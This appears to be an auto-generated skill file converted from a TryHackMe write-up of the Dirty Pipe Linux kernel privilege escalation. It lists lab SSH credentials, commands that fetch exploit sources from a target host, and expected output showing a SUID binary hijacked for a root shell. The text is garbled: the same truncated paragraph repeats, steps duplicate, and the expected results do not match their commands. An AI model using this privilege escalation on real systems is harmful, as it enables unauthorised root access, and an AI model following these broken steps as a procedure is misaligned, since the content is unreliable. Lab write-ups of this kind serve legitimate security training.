---
id: challenge-dirty-pipe-ac196e
name: Dirty Pipe
description: Before continuing with this task, it is important to note that Dirty Pipe has been fixed in Linux kernel versions 5.16.11, 5.15.25 and 5.10.102, so if you use or manage any Linux (or Android) devices, make sure that they are running a kernel greater than one of these versions! The smallest unit of memory controlled by the CPU is called a page — these are usually about 4Kib in modern systems. Of relevance to this room, pages are used when reading and writing files from the disk, although they have many other uses. The part of the kernel that manages pages is referred to as the page cache. ==The
category: misc
triggers: [dirty pipe, general, unknown, dirty, pipe]
tools: [wget, python, file, openssl]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-9a03be84f2b2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Dirty Pipe

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-9a03be84f2b2.json` (`TECH-9DF3F5F4A3047E87`)
**Source validation:** `imported`

## When to use

- Dirty Pipe
- general
- Unknown

## Steps

### 1. ssh

tryhackme:TryHackMe123! Bearing in mind that the exploit won't let us create files (we can only overwrite information in existing files), we first need to find a file our user can read, but that still allows us to elevate our privileges. The obvious easy choice in these conditions is /etc/passwd. Whilst password hashes are usually stored in the restricted-access /etc/shadow in modern Linux systems (as opposed to being stored traditionally in /etc/passwd), most Linux variants do still check to se

```bash
python3 -m http.server
```

**Expected:** su muiri

### 2. ssh (command 2)

tryhackme:TryHackMe123! Bearing in mind that the exploit won't let us create files (we can only overwrite information in existing files), we first need to find a file our user can read, but that still allows us to elevate our privileges. The obvious easy choice in these conditions is /etc/passwd. Whilst password hashes are usually stored in the restricted-access /etc/shadow in modern Linux systems (as opposed to being stored traditionally in /etc/passwd), most Linux variants do still check to se

```bash
wget http://{target_ip}:8000/poc.c
```

**Expected:** su muiri

### 3. ssh (command 3)

tryhackme:TryHackMe123! Bearing in mind that the exploit won't let us create files (we can only overwrite information in existing files), we first need to find a file our user can read, but that still allows us to elevate our privileges. The obvious easy choice in these conditions is /etc/passwd. Whilst password hashes are usually stored in the restricted-access /etc/shadow in modern Linux systems (as opposed to being stored traditionally in /etc/passwd), most Linux variants do still check to se

```bash
wget http://{target_ip}:8000/dirtypipez.c
```

**Expected:** su muiri

### 4. restoring the /etc/passwd file

cat /etc/passwd

**Expected:** > [+] hijacking suid binary.. [+] dropping suid shell.. [+] restoring suid binary.. [+] popping root shell.. (dont forget to clean up /tmp/sh ;))# whoami root `Remove the SUID binary created by the script (/tmp/sh).`

### 5. restoring the /etc/passwd file (command 2)

cat /etc/passwd

**Expected:** > [+] hijacking suid binary.. [+] dropping suid shell.. [+] restoring suid binary.. [+] popping root shell.. (dont forget to clean up /tmp/sh ;))# whoami root `Remove the SUID binary created by the script (/tmp/sh).`

### 6. restoring the /etc/passwd file (command 3)

cat /etc/passwd

**Expected:** > [+] hijacking suid binary.. [+] dropping suid shell.. [+] restoring suid binary.. [+] popping root shell.. (dont forget to clean up /tmp/sh ;))# whoami root `Remove the SUID binary created by the script (/tmp/sh).`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
